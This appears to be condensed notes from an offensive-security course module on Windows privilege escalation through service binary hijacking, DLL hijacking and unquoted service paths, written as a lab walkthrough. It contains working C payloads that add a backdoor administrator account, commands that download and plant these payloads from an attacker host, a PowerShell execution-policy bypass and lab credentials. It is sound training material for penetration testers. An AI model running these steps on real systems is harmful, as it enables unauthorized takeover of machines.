# Module 17.2 — Leveraging Windows Services (OffSec portal capture)

Source: https://portal.offsec.com/courses/pen-200-44065/learning/windows-privilege-escalation-45276/windows-privilege-escalation-185069
Objectives: hijack service binaries; hijack service DLLs; abuse unquoted service paths.
A Windows Service = long-running background exe managed by the Service Control Manager (like Unix daemons); manage via Services snap-in, PowerShell, or sc.exe. Windows services run as LocalSystem (token holds NT AUTHORITY\SYSTEM + BUILTIN\Administrators SIDs), Network Service, or Local Service; creator may pick a domain/local user.

## 17.2.1 Service Binary Hijacking
Scenario: app installed as a service, its binary left Read/Write for all Users group members -> low-priv user replaces it, runs with the service's privileges (e.g. LocalSystem). Execution needs a service restart, or a reboot if start type is Auto.
Lab: RDP to CLIENTWK220 as dave / lab.
Enumerate services (GUI services.msc, Get-Service, or Get-CimInstance which supersedes Get-WmiObject):
  Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}
NOTE: with a network logon (WinRM / bind shell), Get-CimInstance and Get-Service give "permission denied" for non-admins; an interactive logon (RDP) avoids this.
Notable: Apache2.4 "C:\xampp\apache\bin\httpd.exe" -k runservice; mysql C:\xampp\mysql\bin\mysqld.exe --defaults-file=c:\xampp\mysql\bin\my.ini mysql — user-installed under C:\xampp\ (not System32), so dev controls perms.
icacls masks: F=Full, M=Modify, RX=Read+execute, R=Read-only, W=Write-only. (icacls works in PowerShell and cmd; Get-ACL is the alternative.)
  icacls "C:\xampp\apache\bin\httpd.exe"  -> Administrators:(F) SYSTEM:(F) BUILTIN\Users:(RX) Authenticated Users:(RX) — dave cannot replace.
  icacls "C:\xampp\mysql\bin\mysqld.exe"  -> SYSTEM:(F) Administrators:(F) BUILTIN\Users:(F) — writable!
NOTE: absence of the inherited flag (I) means the permission was set deliberately, not inherited. Admins often grant Full when unsure — a security risk.
Malicious binary adduser.c (on Kali):
  #include <stdlib.h>
  int main () { int i; i = system ("net user dave2 password123! /add"); i = system ("net localgroup administrators dave2 /add"); return 0; }
Cross-compile 64-bit (mingw-64):
  x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
Transfer (Kali python3 web server + iwr) then swap (back up original to home for restore):
  iwr -uri http://192.168.48.3/adduser.exe -Outfile adduser.exe
  move C:\xampp\mysql\bin\mysqld.exe mysqld.exe
  move .\adduser.exe C:\xampp\mysql\bin\mysqld.exe
Restart fails: net stop mysql -> "System error 5 has occurred. Access is denied." (dave can't stop services; only admins manage them).
Fallback — check start type:
  Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'mysql'}  -> mysql Auto
Reboot needs SeShutdownPrivilege:
  whoami /priv  -> dave has SeShutdownPrivilege (Enabled) among others.
NOTE: "Disabled" only means the current process hasn't requested the privilege, not that it's unavailable. If SeShutdownPrivilege were absent, wait for the victim to start the service manually.
  shutdown /r /t 0
WARNING: never reboot production systems in a real pentest except with the client's IT staff; a failed boot causes downtime, worse without a current backup.
After reboot, RDP as dave, verify: Get-LocalGroupMember administrators -> CLIENTWK220\dave2 present. Then RunAs for interactive shell, or msfvenom for a reverse shell. Restore: delete planted mysqld.exe, restore original, reboot.
Automated: PowerUp.ps1
  cp /usr/share/windows-resources/powersploit/Privesc/PowerUp.ps1 .
  python3 -m http.server 80
  iwr -uri http://192.168.48.3/PowerUp.ps1 -Outfile PowerUp.ps1
  powershell -ep bypass ; . .\PowerUp.ps1 ; Get-ModifiableServiceFile
NOTE: ExecutionPolicy Bypass required or scripts are blocked. Result for mysql: ModifiableFile mysqld.exe, identity BUILTIN\Users, StartName LocalSystem, AbuseFunction Install-ServiceBinary -Name 'mysql', CanRestart False. Default abuse creates john / Password123! in Administrators; CanRestart False so reboot still needed. But:
  Install-ServiceBinary -Name 'mysql' -> error "Service binary ... not modifiable by the current user."
Cause: Get-ModifiablePath returns empty when a path has an argument. Demonstrated with Get-ModifiablePath -Literal on the plain path (works, BUILTIN\Users), with 'exe argument' (works), with 'exe argument -conf=C:\test\path' (empty). The --defaults-file= argument triggers it -> exploit manually.
LESSON: never blindly trust automated tools; PowerUp finds candidates, then verify manually.

## 17.2.2 DLL Hijacking
DLLs hold reusable code/resources (Unix = Shared Objects). Two methods: (1) overwrite a DLL the service loads — the service may misbehave (real functionality gone) but you still get code execution; (2) hijack the DLL search order.
Standard search order (safe DLL search mode ON by default on all current Windows, added because hijacking was so common):
 1 app load directory; 2 system directory; 3 16-bit system directory; 4 Windows directory; 5 current directory; 6 directories in PATH.
With safe search mode DISABLED, the current directory moves to position 2 (after app dir). Special case: a missing DLL (flawed install/update) — program may run with reduced functionality; drop a malicious DLL of that name in a searched path.
Lab: RDP as steve / securityIsNotAnOption++++++.
  Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname  -> FileZilla 3.63.1 (per online resources it loads TextShaping.dll from its install dir at startup).
Write check:
  echo "test" > 'C:\FileZilla\FileZilla FTP Client\test.txt' ; type ... -> write succeeds.
Procmon (Process Monitor): real-time process/thread/fs/registry activity, needs admin. Standard approach: copy the binary to a local machine, install the service there, run Procmon as admin. Here simulated: launch C:\tools\Procmon\Procmon64.exe, give backupadmin's password admin123admin123! at UAC, accept terms. Filter: Process Name is filezilla.exe Include; Clear; run FileZilla as steve; add filters Operation is CreateFile and Path contains TextShaping.dll. (CreateFile covers create AND open.) Result: first CreateFile in C:\FileZilla\FileZilla FTP Client\ -> NAME NOT FOUND; later ones load it from System32 (success).
DLL mechanics: optional entry point DllMain runs on attach/detach, 4 cases: DLL_PROCESS_ATTACH, DLL_THREAD_ATTACH, DLL_THREAD_DETACH, DLL_PROCESS_DETACH. A DLL without DllMain only provides resources. Payload goes in DLL_PROCESS_ATTACH. Needs #include <windows.h> for Windows types (BOOL).
Final DLL code:
  #include <stdlib.h>
  #include <windows.h>
  BOOL APIENTRY DllMain( HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved ) {
    switch ( ul_reason_for_call ) {
      case DLL_PROCESS_ATTACH:
        int i; i = system ("net user dave3 password123! /add"); i = system ("net localgroup administrators dave3 /add"); break;
      case DLL_THREAD_ATTACH: break; case DLL_THREAD_DETACH: break; case DLL_PROCESS_DETACH: break;
    } return TRUE; }
Compile and plant:
  x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
  iwr -uri http://192.168.48.3/TextShaping.dll -OutFile 'C:\FileZilla\FileZilla FTP Client\TextShaping.dll'
NOTE: the DLL runs with the privileges of whoever starts the app. Starting as steve wouldn't have rights to make an admin; instead wait for a higher-priv user to launch FileZilla. Verify: net user ; net localgroup administrators -> after a few minutes dave3 appears in Administrators. Sources: Exploit-DB + Procmon identified the TextShaping.dll load.

## 17.2.3 Unquoted Service Paths
Use when you can write to a service's main dir or a subdir but cannot replace files inside it. Applies when the binary path has spaces and is NOT quoted. On start, CreateProcess is called; its first param lpApplicationName names the exe. With spaces and no quotes Windows can't tell filename from args, so it reads left to right, at each space treating the preceding text as filename (+ .exe) and the rest as arguments.
Example C:\Program Files\My Program\My Service\service.exe tried as:
  C:\Program.exe
  C:\Program Files\My.exe
  C:\Program Files\My Program\My.exe
  C:\Program Files\My Program\My service\service.exe
Plant a matching-named exe in one of those dirs -> runs with the service's privileges (often LocalSystem). C:\Program.exe and C:\Program Files\My.exe need write access standard users lack; the realistic target is the exe in the software's main directory if permissions are loose.
Lab: RDP as steve / securityIsNotAnOption++++++.
  Get-CimInstance -ClassName win32_service | Select Name,State,PathName  -> GammaService Stopped, C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe (unquoted, multiple spaces).
Better finder (run in cmd.exe to avoid quote-escaping; or Select-String in PS):
  wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """
(wmic service get name,pathname ; drop Windows-dir binaries ; keep only unquoted lines.)
Restart rights exist, no reboot:
  Start-Service GammaService  (warns "Waiting for service...") ; Stop-Service GammaService
Interpreted paths: C:\Program.exe ; C:\Program Files\Enterprise.exe ; C:\Program Files\Enterprise Apps\Current.exe ; C:\Program Files\Enterprise Apps\Current Version\GammaServ.exe
icacls walk:
  icacls "C:\"  -> BUILTIN\Users:(OI)(CI)(RX) — no write.
  icacls "C:\Program Files"  -> Users:(RX) — no write.
  icacls "C:\Program Files\Enterprise Apps"  -> BUILTIN\Users:(OI)(CI)(RX,W) — Users have Write (W)!
So plant Current.exe in C:\Program Files\Enterprise Apps\, reusing adduser.exe from 17.2.1 (creates dave2 / password123!):
  iwr -uri http://192.168.48.3/adduser.exe -Outfile Current.exe
  copy .\Current.exe 'C:\Program Files\Enterprise Apps\Current.exe'
  Start-Service GammaService
Start-Service errors (cross-compiled C doesn't accept leftover path args) but Current.exe still executed: net user -> dave2 exists ; net localgroup administrators -> dave2 member. Restore: stop service, delete Current.exe; Windows uses GammaServ.exe again.
PowerUp:
  iwr http://192.168.48.3/PowerUp.ps1 -Outfile PowerUp.ps1 ; powershell -ep bypass ; . .\PowerUp.ps1 ; Get-UnquotedService
Result: GammaService, ModifiablePath C:\ for Authenticated Users (AppendData/AddSubdirectory), StartName LocalSystem, AbuseFunction Write-ServiceBinary -Name 'GammaService' -Path <HijackPath>, CanRestart True.
  Write-ServiceBinary -Name 'GammaService' -Path "C:\Program Files\Enterprise Apps\Current.exe"  (Command: net user john Password123! /add && timeout /t 5 && net loc...)
  Restart-Service GammaService  (fails to start, same reason, but payload ran) ; net user -> john ; net localgroup administrators -> john member.
Closing: needs a specific combination of requirements but is easily exploitable and worth checking.
